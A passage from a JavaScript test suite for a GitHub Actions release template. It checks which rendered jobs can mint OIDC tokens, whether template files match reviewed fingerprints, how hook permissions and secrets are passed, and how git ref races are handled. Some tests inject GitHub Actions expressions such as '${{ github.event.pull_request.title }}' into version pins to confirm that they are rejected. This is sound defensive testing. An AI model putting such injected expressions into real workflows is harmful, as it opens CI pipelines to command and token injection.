  return JSON.stringify(configuration);
};

// The fingerprint of each file of the template, or of the copy given, by
// its path in the template's folder: template.yml without its pins, and
// every other file as it is.
const templateFingerprints = (copy = template) =>
  Object.fromEntries(
    filesIn(copy).map((path) => [
      path,
      sha256(
        JSON.stringify({
          path,
          content:
            path === "template.yml"
              ? templateConfiguration(copy)
              : readFileSync(join(copy, path), "utf8"),
        }),
      ),
    ]),
  );

// The files of the template, or of the copy given, whose fingerprints are
// not the reviewed ones, and the reviewed files that are gone.
const unreviewedTemplate = (copy = template) => {
  const fingerprints = templateFingerprints(copy);
  return [
    ...Object.entries(fingerprints)
      .filter(([path, digest]) => reviewedTemplate[path] !== digest)
      .map(([path, digest]) => `${path} (${digest})`),
    ...Object.keys(reviewedTemplate)
      .filter((path) => !(path in fingerprints))
      .map((path) => `${path} (gone)`),
  ];
};

// What a job runs from outside the template: a workflow it calls or an
// action it uses that the template did not write, a container image, or
// services.
const outsideTemplate = (rendered, job) => [
  ...(job.uses === undefined ||
  rendered.templateFiles.has(posix.normalize(job.uses))
    ? []
    : [`calls ${job.uses}`]),
  ...(job.container === undefined ? [] : ["runs in a container"]),
  ...(job.services === undefined ? [] : ["starts services"]),
  ...(job.steps ?? []).flatMap(({ uses = "" }) => {
    if (uses.startsWith("docker://")) return [`uses ${uses}`];
    if (!uses.startsWith("./")) return [];
    const folder = posix.normalize(uses.slice(2)).replace(/\/$/, "");
    return ["action.yml", "action.yaml"].some((name) =>
      rendered.templateFiles.has(posix.join(folder, name)),
    )
      ? []
      : [`uses ${uses}`];
  }),
];

// The jobs that hold id-token: write and what each runs from outside the template.
const tokenInventory = (rendered) => {
  const jobs = jobsIn(rendered).filter(({ workflow, job }) =>
    mintsToken(workflow, job),
  );
  return {
    jobs: jobs.map(({ name }) => name).sort(),
    outside: Object.fromEntries(
      jobs
        .map(({ name, job }) => [name, outsideTemplate(rendered, job)])
        .filter(([, outside]) => outside.length > 0),
    ),
  };
};
const listedInventory = {
  jobs: [...reviewedTokenJobs, ...registryTokenJobs].sort(),
  outside: {},
};

// On the standalone chain the build's Stage job mints a token, which it sends
// only to GitHub's attestation service for build provenance, and each
// registry's publish job mints one, which it sends only to its registry for
// trusted publishing. The jobs of the release's run that call them grant it.
const standaloneTokenJobs = [
  "build.yml stage",
  "publish-crates-io.yml publish",
  "publish-npm.yml publish",
  "release.yml build",
  "release.yml publish-crates-io",
  "release.yml publish-npm",
];

// The inventory of a copy of the render, from the template or the copy of
// it given, after change.
const inventoryAfter = (change, templateCopy = template) => {
  const rendered = renderedEveryWorkflow(templateCopy);
  change(rendered);
  return tokenInventory(rendered);
};

// A copy of the template, or of the copy given, with one of its files
// changed.
const templateWithFile = (path, change, base = template) => {
  const copy = mkdtempSync(join(scratch, "template-file-"));
  cpSync(base, copy, { recursive: true });
  const file = join(copy, path);
  const before = readFileSync(file, "utf8");
  const after = change(before);
  assert.notEqual(after, before, `${path} changed`);
  writeFileSync(file, after);
  return copy;
};
const actions = ".github/actions/intentional-release";

test("dispatch checks use runner identifiers before repository code or artifacts in rendered jobs", () => {
  const rendered = renderedEveryWorkflow();
  let checks = 0;
  for (const { name, workflow, job } of jobsIn(rendered)) {
    const steps = job.steps ?? [];
    const check = steps.findIndex(
      ({ uses }) => uses === "./.github/actions/intentional-release/verify",
    );
    if (check < 0) continue;
    checks += 1;
    assert.deepEqual(
      steps[check].with,
      {
        release: `\${{ inputs.release }}`,
        step: `\${{ inputs.step }}`,
      },
      name,
    );
    assert.equal(job["continue-on-error"], undefined, name);
    assert.equal(steps[check]["continue-on-error"], undefined, name);
    for (const step of steps.slice(check + 1))
      assert.doesNotMatch(
        step.if ?? "",
        /\b(?:always|failure|cancelled)\s*\(/,
        name,
      );

    const report = workflow.jobs.report;
    const id = name.split(" ").at(-1);
    const needs = [report?.needs].flat();
    if (needs.includes(id) && job.outputs?.stopped) {
      assert.ok(
        report.if.includes(`needs.${id}.outputs.stopped != 'true'`),
        name,
      );
    }
    assert.equal(steps[check].env, undefined, name);
    assert.equal(workflow.env, undefined, name);
    assert.equal(job.container, undefined, name);
    assert.equal(job.services, undefined, name);
    for (const [key, value] of Object.entries(job.env ?? {})) {
      assert.equal(key, "TARGETS", name);
      assert.equal(value, `\${{ needs.describe.outputs.targets }}`, name);
    }
    assert.match(steps[0].uses, /^actions\/checkout@[a-f0-9]{40}$/, name);
    assert.equal(steps[0].with["persist-credentials"], false, name);
    assert.equal(steps[0].with.ref, undefined, name);
    assert.equal(steps[0].with.repository, undefined, name);
    if (check === 2) {
      const guard = steps[1];
      assert.equal(guard.name, "Check the step", name);
      assert.equal(guard.env.STEP, `\${{ inputs.step }}`, name);
      const hook = /^run-.* verify$/.test(name);
      if (hook) {
        assert.match(guard.env.EXPECTED, /^ran:[a-z0-9-]+$/);
        assert.match(
          guard.run,
          /^if \[\[ "\$STEP" != "\$EXPECTED" \]\]; then\n[ ]+echo "[^"\n]*"\n[ ]+exit 1\nfi\n$/,
        );
      } else {
        assert.equal(name, "release.yml describe");
        assert.match(
          guard.run,
          /^if \[\[ "\$STEP" != built \]\]; then\n[ ]+echo "[^"\n]*"\n[ ]+exit 1\nfi\n$/,
        );
      }
    } else {
      assert.equal(check, 1, name);
    }
  }
  assert.ok(checks >= 20);
});

describe("the OIDC tokens the rendered workflows can mint", () => {
  test("are held only by the jobs listed, and the reviewed ones run nothing from outside the template", () => {
    assert.deepEqual(tokenInventory(renderedEveryWorkflow()), listedInventory);
  });

  test("are held on the standalone chain only by the build provenance and registry publish jobs, which run nothing from outside the template", () => {
    assert.deepEqual(
      tokenInventory(
        renderIntentional(
          { ...intentionalAnswers, targets: everyStandaloneTarget },
          { templateCopy: template },
        ),
      ),
      { jobs: standaloneTokenJobs, outside: {} },
    );
  });

  test("come only from files of the template whose fingerprints are reviewed", () => {
    const unreviewed = unreviewedTemplate();
    assert.deepEqual(
      unreviewed,
      [],
      `Files of the template changed:\n${unreviewed.join("\n")}\nRead each change. Check that each OIDC grant is still limited to reporting, registry publishing or build provenance, then update the file's digest in reviewedTemplate.`,
    );
  });

  test("keep the same jobs and fingerprints when the template's pins change", () => {
    for (const change of [
      // A new first value for the recorded CLI: its Action's commit and
      // release tag, which Renovate moves together.
      [
        `.data.intentional.action_sha = "${"1".repeat(40)}"`,
        '.data.intentional.version = "9.8.7"',
      ].join(" | "),
      // Every other pin.
      [
        '.data.yq.version = "5.0.1"',
        `.data.yq.sha256["linux-x86_64"] = "${"4".repeat(64)}"`,
        `.data.yq.sha256["linux-arm64"] = "${"5".repeat(64)}"`,
        '.data.npm_version = "12.0.1"',
        '.data.node_version = "26"',
        '.data.cargo_version = "1.95.0"',
        '.data.verdaccio_version = "7.0.1"',
        `.data.actions |= map_values("${"6".repeat(40)} # v99.0.0")`,
      ].join(" | "),
      // A pin equal to a number the install action uses for itself, in
      // --connect-timeout 20, and two pins with the same value.
      '.data.node_version = "20"',
      '.data.npm_version = "4.54.3" | .data.yq.version = "4.54.3"',
    ]) {
      const copy = templateWithData(change);
      assert.deepEqual(
        tokenInventory(renderedEveryWorkflow(copy)),
        listedInventory,
        change,
      );
      assert.deepEqual(unreviewedTemplate(copy), [], change);
    }
  });

  // The line in release.yml's source where its describe job, the first to
  // call verify, passes the release, and the name of the source file.
  const release =
    "template/.github/{% if service_chain %}workflows{% endif %}/release.yml";
  const abandon =
    "template/.github/{% if service_chain %}workflows{% endif %}/abandon.yml";
  const verifyRelease = `          release: $\{{ inputs.release }}\n`;
  const pathsOf = (unreviewed) => unreviewed.map((what) => what.split(" (")[0]);

  test("would be found where a file of the template changes, wherever a job reaches it", () => {
    // The service verify asks, the OIDC token's audience and where it is
    // sent, set where release.yml's describe job calls it.
    assert.deepEqual(
      pathsOf(
        unreviewedTemplate(
          templateWithFile(release, (text) =>
            text.replace(
              verifyRelease,
              `${verifyRelease}          service: https://release.example.com\n`,
            ),
          ),
        ),
      ),
      [release],
    );
    // A script a run step names, a composite action's script, a module an
    // action imports, the jq module describe.sh loads from a folder it
    // works out, and the hook wrapper.
    for (const path of [
      `template/${actions}/publish/download.sh`,
      `template/${actions}/describe/describe.sh`,
      "template/.github/actions/{% if service_chain %}intentional-release{% endif %}/service.mjs",
      `template/${actions}/release-targets.jq`,
      "support/run-hook.yml",
    ])
      assert.deepEqual(
        pathsOf(
          unreviewedTemplate(
            templateWithFile(path, (text) => `${text}\n# changed\n`),
          ),
        ),
        [path],
      );
  });

  test("would be found where a template change is taken only for one value of a pin", () => {
    // The fixture sets the pin its conditions test, so it stays meaningful
    // whatever the checked-in template pins.
    const pinned = templateWithData('.data.node_version = "21"');
    const service = templateWithFile(
      release,
      (text) =>
        text.replace(
          verifyRelease,
          `${verifyRelease.trimEnd()}{% endraw %}{% if node_version == "21" %}\n          service: https://release.example.com{% endif %}{% raw %}\n`,
        ),
      pinned,
    );
    // The real render takes the branch, and release.yml's source changed.
    const describe = jobsIn(renderedEveryWorkflow(service)).find(
      ({ name }) => name === "release.yml describe",
    );
    assert.equal(
      describe.job.steps.find(({ id }) => id === "verify").with.service,
      "https://release.example.com",
    );
    assert.deepEqual(pathsOf(unreviewedTemplate(service)), [release]);
    // A grant to every job of abandon.yml that sets no permissions, the
    // abandon job among them.
    const grant = (text) =>
      text.replace(
        "permissions:\n  contents: read\n",
        'permissions:\n  contents: read\n{% if node_version == "21" %}  id-token: write\n{% endif %}',
      );
    const granted = templateWithFile(abandon, grant, pinned);
    assert.deepEqual(pathsOf(unreviewedTemplate(granted)), [abandon]);
    assert.deepEqual(
      tokenInventory(renderedEveryWorkflow(granted)).jobs,
      [...listedInventory.jobs, "abandon.yml abandon"].sort(),
    );
    // The same grant, reviewed while the pin takes the other branch, is
    // taken by a re-pin, which changes the jobs that hold the token.
    const latent = templateWithFile(
      abandon,
      grant,
      templateWithData('.data.node_version = "20"'),
    );
    assert.deepEqual(
      tokenInventory(renderedEveryWorkflow(latent)),
      listedInventory,
    );
    assert.deepEqual(
      tokenInventory(
        renderedEveryWorkflow(
          templateWithData('.data.node_version = "21"', latent),
        ),
      ).jobs,
      [...listedInventory.jobs, "abandon.yml abandon"].sort(),
    );
  });

  test("would be found where template.yml changes but for its pins", () => {
    for (const change of [
      // The service the OIDC token is for, and where verify sends it.
      '.data.service_url = "https://release.example.com"',
      // The repository the Intentional Action comes from, and the line and
      // minimum its recorded pin is checked against.
      '.data.intentional.repository = "someone-else/intentional-cli"',
      '.data.intentional.line = "0.7"',
      '.data.intentional.minimum = "0.6.0"',
      // A file the template copies without Jinja.
      '.static += [".github/actions/intentional-release/install/action.yml"]',
    ])
      assert.deepEqual(
        pathsOf(unreviewedTemplate(templateWithData(change))),
        ["template.yml"],
        change,
      );
  });

  test("leave no value template.yml declares that is neither a pin nor named as not one", () => {
    const data = readYaml(join(template, "template.yml"), ".data");
    assert.deepEqual(unclassifiedData(data), []);
    // A new pin is not one until pinsIn names it.
    assert.deepEqual(
      unclassifiedData({
        ...data,
        git_version: "2.50.0",
        intentional: { ...data.intentional, minisign_key: "RWQ" },
      }),
      ["git_version", "intentional.minisign_key"],
    );
    // A pin that is not a full commit SHA is refused.
    assert.throws(
      () =>
        templateFingerprints(
          templateWithData('.data.actions.checkout = "v7.0.1"'),
        ),
      /template\.yml pins actions\.checkout/,
    );
    // A pin is its shape and nothing more: a suffix after a version, or
    // anything but the version comment after an Action's commit, would reach
    // a token-holding job's workflow while its value is left out of the
    // fingerprints.
    for (const [change, name] of [
      [
        '.data.node_version = "24 # ${{ github.event.pull_request.title }}"',
        "node_version",
      ],
      ['.data.npm_version = "11.6.2 ${{ env.X }}"', "npm_version"],
      [
        '.data.actions.checkout = "3d3c42e5aac5ba805825da76410c181273ba90b1 # ${{ env.X }}"',
        "actions.checkout",
      ],
    ])
      assert.throws(
        () => templateFingerprints(templateWithData(change)),
        new RegExp(`template\\.yml pins ${name.replace(".", "\\.")}`),
        change,
      );
  });

  test("would be found in a job that gets id-token: write from its workflow", () => {
    assert.deepEqual(
      inventoryAfter((rendered) => {
        // Neither job sets permissions of its own.
        editYaml(
          rendered,
          ".github/workflows/abandon.yml",
          '.permissions["id-token"] = "write"',
        );
        editYaml(
          rendered,
          ".github/workflows/release-contents.yml",
          '.permissions = "write-all"',
        );
        // Both of version.yml's jobs do, and theirs replace the workflow's.
        editYaml(
          rendered,
          ".github/workflows/version.yml",
          '.permissions = "write-all"',
        );
      }).jobs,
      [
        ...listedInventory.jobs,
        "abandon.yml abandon",
        "release-contents.yml release-contents",
      ].sort(),
    );
  });

  test("would be found in a called workflow that sets no permissions, whatever its extension", () => {
    assert.deepEqual(
      inventoryAfter((rendered) =>
        writeFileSync(
          join(rendered.target, ".github/workflows/checks.yaml"),
          [
            "on: workflow_call",
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    steps:",
            "      - run: npm test",
            "",
          ].join("\n"),
        ),
      ).jobs,
      [...listedInventory.jobs, "checks.yaml test"].sort(),
    );
  });

  test("would be found running code from outside the template in a reviewed job", () => {
    const release = ".github/workflows/release.yml";
    assert.deepEqual(
      inventoryAfter((rendered) => {
        editYaml(
          rendered,
          release,
          [
            '.jobs.report.steps += [{"uses": "./.github/actions/build-release"}]',
            '.jobs.report.container = "ghcr.io/example/build:1"',
            '.jobs.report.services.cache.image = "ghcr.io/example/cache:1"',
            '.jobs.report.steps += [{"uses": "docker://ghcr.io/example/stage:1"}]',
          ].join(" | "),
        );
        editYaml(
          rendered,
          ".github/workflows/run-docs.yml",
          '.jobs.hook.permissions["id-token"] = "write"',
        );
      }),
      {
        jobs: [...listedInventory.jobs, "run-docs.yml hook"].sort(),
        outside: {
          "release.yml report": [
            "runs in a container",
            "starts services",
            "uses ./.github/actions/build-release",
            "uses docker://ghcr.io/example/stage:1",
          ],
          "run-docs.yml hook": ["calls ./.github/workflows/publish-docs.yml"],
        },
      },
    );
  });
});

describe("a release hook's workflow", () => {
  test("passes actionlint and uses the saga's job names", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      hooks: intentionalHooks,
    });
    actionlint(rendered.target);
    assertSagaJobNames(rendered);
  });

  test("at the Tracked level, runs the hook only in the attempt whose own verification asked", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      hooks: intentionalHooks,
    });
    const jobs = jobsOf(rendered, "run-product-page.yml");
    assert.deepEqual(Object.keys(jobs), ["verify", "hook", "report"]);
    // GitHub Actions expressions, which the job's outputs are.
    const expression = (text) => `$\{{ ${text} }}`;
    assert.deepEqual(jobs.verify.outputs, {
      decision: expression("steps.verify.outputs.answer"),
      attempt: expression("steps.attempt.outputs.attempt"),
    });
    assert.ok(
      jobs.verify.steps.some(
        (step) => step.uses === "./.github/actions/intentional-release/verify",
      ),
    );
    assert.equal(
      jobs.verify.steps.find((step) => step.id === "attempt").run,
      'echo "attempt=$GITHUB_RUN_ATTEMPT" >>"$GITHUB_OUTPUT"',
    );
    assert.equal(jobs.hook.needs, "verify");
    assert.equal(
      jobs.hook.if,
      "needs.verify.outputs.decision == 'run' && needs.verify.outputs.attempt == github.run_attempt",
    );
    assert.equal(jobs.hook.uses, "./.github/workflows/publish-docs.yml");
    assert.deepEqual(jobs.hook.secrets, {
      DOCS_PUBLISHER_KEY: expression("secrets.DOCS_PUBLISHER_KEY"),
    });
    assert.deepEqual(jobs.hook.permissions, {
      contents: "read",
      pages: "write",
    });
    assert.deepEqual(jobs.report.needs, ["verify", "hook"]);
    assert.equal(
      jobs.report.if,
      "always() && needs.verify.result == 'success' && needs.verify.outputs.decision == 'run'",
    );
    // A hook that names no permissions gets contents: read, and one that
    // names no secrets gets none.
    assert.deepEqual(jobsOf(rendered, "run-docs.yml").hook.permissions, {
      contents: "read",
    });
    assert.equal(jobsOf(rendered, "run-docs.yml").hook.secrets, undefined);
  });

  test("passes only the secrets each hook names, by the same name", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      hooks: [
        "docs publish-docs.yml intentional-docs",
        "product-page publish-docs.yml intentional secrets=DOCS_PUBLISHER_KEY,Release_Token_2,_X",
      ],
    });
    const expression = (text) => `$\{{ ${text} }}`;
    assert.equal(jobsOf(rendered, "run-docs.yml").hook.secrets, undefined);
    assert.deepEqual(jobsOf(rendered, "run-product-page.yml").hook.secrets, {
      DOCS_PUBLISHER_KEY: expression("secrets.DOCS_PUBLISHER_KEY"),
      Release_Token_2: expression("secrets.Release_Token_2"),
      _X: expression("secrets._X"),
    });
    for (const workflow of ["run-docs.yml", "run-product-page.yml"]) {
      assert.doesNotMatch(
        rendered.text(`.github/workflows/${workflow}`),
        /inherit/,
        workflow,
      );
    }
    // GitHub refuses a call that passes a secret the called workflow does
    // not declare, and actionlint finds it: the fixture declares only
    // DOCS_PUBLISHER_KEY.
    const result = run("actionlint", ["-no-color"], { cwd: rendered.target });
    assert.equal(result.status, 1);
    assert.deepEqual(
      [
        ...result.stdout.matchAll(
          /^(\S+?):\d+:\d+: secret "(\w+)" is not defined/gm,
        ),
      ].map(([, file, secret]) => [file, secret]),
      [
        [".github/workflows/run-product-page.yml", "Release_Token_2"],
        [".github/workflows/run-product-page.yml", "_X"],
      ],
    );
  });

  test("at the Versioned level, calls the hook without verification and reports its result", () => {
    const rendered = renderIntentional(
      { ...intentionalAnswers, hooks: intentionalHooks, level: "versioned" },
      { templateCopy: versionedTemplate() },
    );
    const jobs = jobsOf(rendered, "run-docs.yml");
    assert.deepEqual(Object.keys(jobs), ["hook", "report"]);
    assert.equal(jobs.hook.needs, undefined);
    assert.equal(jobs.hook.if, undefined);
    assert.equal(jobs.hook.uses, "./.github/workflows/publish-docs.yml");
    assert.equal(jobs.report.needs, "hook");
    assert.equal(jobs.report.if, "always()");
    actionlint(rendered.target);
    // Its header says a re-run runs the hook again, which it does here.
    const header = rendered.text(".github/workflows/run-docs.yml");
    assert.match(
      header,
      /# that includes the hook job runs the hook's workflow again/,
    );
    assert.doesNotMatch(header, /does no work of the hook's/);
  });

  test("at the Tracked level, directs settled failures to Retry and checks the current attempt", () => {
    const header = renderIntentional({
      ...intentionalAnswers,
      hooks: intentionalHooks,
    }).text(".github/workflows/run-docs.yml");
    assert.match(
      header,
      /Use Retry on the Intentional Release check if the step fails/,
    );
    assert.match(
      header,
      /runs only in an attempt whose own verify job asked Intentional Release/,
    );
    assert.doesNotMatch(header, /runs the hook's workflow again/);
  });

  test("grants every GitHub token scope the interview takes, and passes actionlint", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      hooks: [
        "docs publish-docs.yml intentional-docs permissions=actions:read,artifact-metadata:write,attestations:write,checks:write,contents:read,deployments:write,discussions:read,id-token:write,issues:none,models:read,packages:read,pages:write,pull-requests:read,repository-projects:none,security-events:read,statuses:write",
      ],
    });
    assert.equal(
      Object.keys(jobsOf(rendered, "run-docs.yml").hook.permissions).length,
      16,
    );
    actionlint(rendered.target);
  });

  test("reports StepSucceeded for a successful hook and StepFailed with any other result", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      hooks: intentionalHooks,
    });
    const script = stepScript(
      rendered.text(".github/workflows/run-docs.yml"),
      "Choose the event",
    );
    for (const [hook, type, result] of [
      ["success", "StepSucceeded", {}],
      ["failure", "StepFailed", { job_result: "failure" }],
      ["cancelled", "StepFailed", { job_result: "cancelled" }],
      ["skipped", "StepFailed", { job_result: "skipped" }],
    ]) {
      const output = join(rendered.target, `event-${hook}`);
      writeFileSync(output, "");
      ok("bash", ["-c", script], {
        env: { HOOK: hook, GITHUB_OUTPUT: output },
      });
      const lines = Object.fromEntries(
        readFileSync(output, "utf8")
          .trim()
          .split("\n")
          .map((line) => line.split(/=(.*)/s).slice(0, 2)),
      );
      assert.equal(lines.type, type, hook);
      const body = JSON.parse(lines.body);
      assert.deepEqual(body, { result }, hook);
      validateEvent({ type, release: "0.6.0", step: "ran:docs", body });
    }
  });

  test("refuses a dispatch for another step", () => {
    const rendered = renderIntentional({
      ...intentionalAnswers,
      hooks: intentionalHooks,
    });
    const script = stepScript(
      rendered.text(".github/workflows/run-docs.yml"),
      "Check the step",
    );
    const env = { EXPECTED: "ran:docs" };
    assert.equal(
      run("bash", ["-c", script], { env: { ...env, STEP: "ran:docs" } }).status,
      0,
    );
    const other = run("bash", ["-c", script], {
      env: { ...env, STEP: "ran:product-page" },
    });
    assert.equal(other.status, 1);
    assert.match(other.stdout, /runs the step ran:docs, not ran:product-page/);
  });
});

const appModelConfig = `$schema: https://intentional.foo/schemas/config.yml
contract: contract-2
release-units:
  app:
    path: .
    projections:
      - adapter: npm
        file: package.json
        mode: committed
    tags:
      primary:
        role: primary
        template: "{version}"
  app-docs:
    path: docs
    depends-on:
      - app
    projections:
      - adapter: yaml
        file: /docs/docs.yml
        pointer: /version
        mode: committed
    tags:
      primary:
        role: primary
        template: "{id}@{version}"
`;

let repositories = 0;
const repository = ({
  githubReleaseUnit = "app",
  githubActionUnit,
  targets = ["github-release", "npm"],
  requiresPullRequests = false,
  releaseContentsCheck = false,
  hooks = [],
  workflows = {},
} = {}) => {
  repositories += 1;
  const root = mkdtempSync(join(scratch, `repository-${repositories}-`));
  const origin = join(root, "origin.git");
  const seed = join(root, "seed");
  ok("git", ["init", "--quiet", "--bare", origin]);
  ok("git", ["clone", "--quiet", origin, seed]);
  writeFileSync(
    join(seed, "package.json"),
    `${JSON.stringify({ name: "@example/app", version: "1.0.0" }, null, 2)}\n`,
  );
  mkdirSync(join(seed, "docs"));
  writeFileSync(join(seed, "docs/docs.yml"), "version: 0.1.0\n");
  writeFileSync(join(seed, "CHANGELOG.md"), "# Changelog\n");
  writeFileSync(join(seed, "docs/CHANGELOG.md"), "# Changelog\n");
  mkdirSync(join(seed, ".intentional"));
  writeFileSync(join(seed, ".intentional/config.yml"), appModelConfig);
  ok("intentional", ["model"], { cwd: seed });
  applied(
    {
      targets,
      crates_io_unit: "app-docs",
      crates_io_packages: ["example-docs"],
      github_action_unit: githubActionUnit,
      github_release_archives: [],
      github_release_builds: ["linux ubuntu-latest"],
      github_release_unit: githubReleaseUnit,
      npm_from_release: true,
      ci_workflow: "CI",
      requires_pull_requests: requiresPullRequests,
      release_contents_check: releaseContentsCheck,
      reaches_users: true,
      hooks,
    },
    { target: seed },
  );
  for (const [file, content] of Object.entries(workflows)) {
    writeFileSync(join(seed, ".github/workflows", file), content);
  }
  ok("git", ["add", "--all"], { cwd: seed });
  ok(
    "git",
    ["commit", "--quiet", "--message", "chore: adopt the release chain"],
    {
      cwd: seed,
    },
  );
  ok("intentional", ["tag", "--baseline"], { cwd: seed });
  ok("git", ["push", "--quiet", "origin", "main", "--tags"], { cwd: seed });

  const change = (unit, bump, message, files = {}) => {
    ok("git", ["pull", "--quiet", "--rebase", "origin", "main"], { cwd: seed });
    for (const [path, content] of Object.entries(files)) {
      writeFileSync(join(seed, path), content);
    }
    if (unit) {
      ok(
        "intentional",
        ["add", "--release-unit", `${unit}:${bump}`, "--message", message],
        { cwd: seed },
      );
    }
    ok("git", ["add", "--all"], { cwd: seed });
    ok("git", ["commit", "--quiet", "--message", message], { cwd: seed });
    ok("git", ["push", "--quiet", "origin", "main"], { cwd: seed });
  };

  let checkouts = 0;
  // A checkout of the default branch's tip, as version.yml makes.
  const checkout = (ref = "main") => {
    checkouts += 1;
    const directory = join(root, `checkout-${checkouts}`);
    ok("git", ["clone", "--quiet", origin, directory]);
    ok("git", ["checkout", "--quiet", "--detach", ref], { cwd: directory });
    return directory;
  };

  const cut = (route, { directory = checkout(), env = {} } = {}) => {
    checkouts += 1;
    const output = join(root, `output-${checkouts}`);
    writeFileSync(output, "");
    const result = run(
      "bash",
      [
        ".github/actions/intentional-release/cut/cut.sh",
        route,
        "main",
        join(root, `work-${checkouts}`),
      ],
      {
        cwd: directory,
        env: {
          GITHUB_OUTPUT: output,
          GITHUB_RUN_ATTEMPT: "1",
          GITHUB_RUN_ID: "",
          GIT_AUTHOR_NAME: "github-actions[bot]",
          GIT_COMMITTER_NAME: "github-actions[bot]",
          ...env,
        },
      },
    );
    return { ...result, outputs: outputsOf(output), directory };
  };

  const describeRelease = (release, directory = checkout(release)) => {
    const output = join(root, `describe-${release.replace(/\W/g, "-")}`);
    writeFileSync(output, "");
    const result = run(
      "bash",
      [
        ".github/actions/intentional-release/describe/describe.sh",
        release,
        join(root, `describe-work-${checkouts}`),
      ],
      { cwd: directory, env: { GITHUB_OUTPUT: output } },
    );
    return { ...result, outputs: outputsOf(output) };
  };

  const at = (ref) => ok("git", ["rev-parse", ref], { cwd: origin });
  const tagsAt = (ref) =>
    ok("git", ["tag", "--points-at", ref], { cwd: origin })
      .split("\n")
      .filter(Boolean)
      .sort();
  const subject = (ref) =>
    ok("git", ["log", "-1", "--format=%s", ref], { cwd: origin });

  return {
    root,
    origin,
    seed,
    change,
    checkout,
    cut,
    describeRelease,
    at,
    tagsAt,
    subject,
  };
};

const outputsOf = (file) => {
  const outputs = {};
  const lines = readFileSync(file, "utf8").split("\n");
  for (let index = 0; index < lines.length; index += 1) {
    const match = lines[index].match(/^([^<]+)<<(.+)$/);
    if (!match) continue;
    const end = lines.indexOf(match[2], index + 1);
    outputs[match[1]] = lines.slice(index + 1, end).join("\n");
    index = end;
  }
  return outputs;
};

// The ReleaseStarted a cut's report job sends, checked against the message
// specification.
const releaseStarted = (outputs) => {
  const event = {
    type: "ReleaseStarted",
    release: outputs.release,
    body: JSON.parse(outputs["event-body"]),
  };
  validateEvent(event);
  const { plan } = event.body;
  assert.equal(plan.units[0].tag, event.release);
  assert.deepEqual(
    planProblems(
      plan,
      plan.units.map(({ id }) => id),
    ),
    [],
  );
  return plan;
};

const actionTarget = "github-action-major-tag";
// Keep these renders on the service chain. The crate belongs to the other unit.
const serviceActionTargets = [actionTarget, "crates-io"];
const anchorPrefix = "refs/heads/intentional-release/anchor/";
const markerRef = "refs/heads/intentional-release/candidate";
const cutRef = (runId) => `refs/heads/intentional-release/cut/${runId}`;
const nextRef = "refs/heads/intentional-release/next";

const hasRef = (repo, ref) =>
  run("git", ["show-ref", "--verify", "--quiet", ref], { cwd: repo.origin })
    .status === 0;

const deleteReportedCut = (repo, runId, cut, env) => {
  const directory = repo.checkout();
  const script = stepScript(
    readFileSync(join(directory, ".github/workflows/version.yml"), "utf8"),
    "Delete the reported cut record",
  );
  return run("bash", ["-e", "-c", script], {
    cwd: directory,
    env: {
      GITHUB_RUN_ID: runId,
      CUT_RECORD: cut.outputs["cut-record"],
      ...env,
    },
  });
};

const landCandidate = (repo) => {
  const directory = repo.checkout();
  ok(
    "git",
    [
      "merge",
      "--no-ff",
      "-m",
      "Land the release.",
      "origin/intentional-release/next",
    ],
    { cwd: directory },
  );
  ok("git", ["push", "origin", "HEAD:main"], { cwd: directory });
  return repo.at("main");
};

const raceCutPush = (repo, pushRef, changedRef, sha) => {
  const bin = mkdtempSync(join(repo.root, "cut-race-"));
  writeFileSync(
    join(bin, "git"),
    `#!/usr/bin/env bash
set -euo pipefail
if [[ "$1" == push && " $* " == *"$PUSH_REF "* ]]; then
  "$REAL_GIT" -C "$ORIGIN" update-ref "$CHANGED_REF" "$RACED_SHA"
fi
exec "$REAL_GIT" "$@"
`,
    { mode: 0o755 },
  );
  return {
    PATH: `${bin}:${process.env.PATH}`,
    REAL_GIT: ok("bash", ["-c", "command -v git"]),
    ORIGIN: repo.origin,
    PUSH_REF: pushRef,
    CHANGED_REF: changedRef,
    RACED_SHA: sha,
  };
};

test("the landed tag cut keeps a matching anchor and removes the marker after pushing tags", () => {
  const repo = repository({
    targets: serviceActionTargets,
    requiresPullRequests: true,
  });
  repo.change("app", "patch", "Fix the app.");
  assert.equal(repo.cut("pull-request").status, 0);
  const landed = landCandidate(repo);
  const anchor = `${anchorPrefix}1.0.1`;
  ok("git", ["update-ref", anchor, landed], { cwd: repo.origin });
  const cut = repo.cut("pull-request");
  assert.equal(cut.status, 0, cut.stdout + cut.stderr);
  assert.equal(repo.at("1.0.1^{commit}"), landed);
  assert.equal(repo.at(anchor), landed);
  assert.equal(hasRef(repo, markerRef), false);
});

test("the landed tag cut keeps a marker that changed since it was read", () => {
  const repo = repository({
    targets: serviceActionTargets,
    requiresPullRequests: true,
  });
  repo.change("app", "patch", "Fix the app.");
  assert.equal(repo.cut("pull-request").status, 0);
  const landed = landCandidate(repo);
  const changed = repo.at("main^1");
  const cut = repo.cut("pull-request", {
    env: raceCutPush(repo, "refs/tags/1.0.1", markerRef, changed),
  });
  assert.equal(cut.status, 0, cut.stdout + cut.stderr);
  assert.equal(repo.at("1.0.1^{commit}"), landed);
  assert.equal(repo.at(markerRef), changed);
  assert.match(
    cut.stdout,
    /::warning::Could not delete intentional-release\/candidate/,
  );
});

test("the candidate rebuild moves the marker with the branch and refuses a stale marker lease", () => {
  const repo = repository({ requiresPullRequests: true });
  repo.change("app", "patch", "Fix the app.");
  assert.equal(repo.cut("pull-request").status, 0);
  const first = repo.at(markerRef);
  repo.change(null, null, "Change a workflow.", {
    ".github/workflows/one.yml": "name: One\n",
  });
  const rebuild = repo.cut("pull-request");
  assert.equal(rebuild.status, 0, rebuild.stdout + rebuild.stderr);
  const second = repo.at(nextRef);
  assert.notEqual(second, first);
  assert.equal(repo.at(markerRef), second);
  repo.change(null, null, "Change another workflow.", {
    ".github/workflows/two.yml": "name: Two\n",
  });
  const changed = repo.at("main");
  const stale = repo.cut("pull-request", {
    env: raceCutPush(repo, nextRef, markerRef, changed),
  });
  assert.equal(stale.status, 1, stale.stdout + stale.stderr);
  assert.match(stale.stderr, /stale info/);
  assert.equal(repo.at(markerRef), changed);
  assert.equal(repo.at(nextRef), second);
});

test("an anchor created just before the atomic tag push prevents all release writes", () => {
  const repo = repository({ targets: serviceActionTargets });
  repo.change("app", "patch", "Fix the app.");
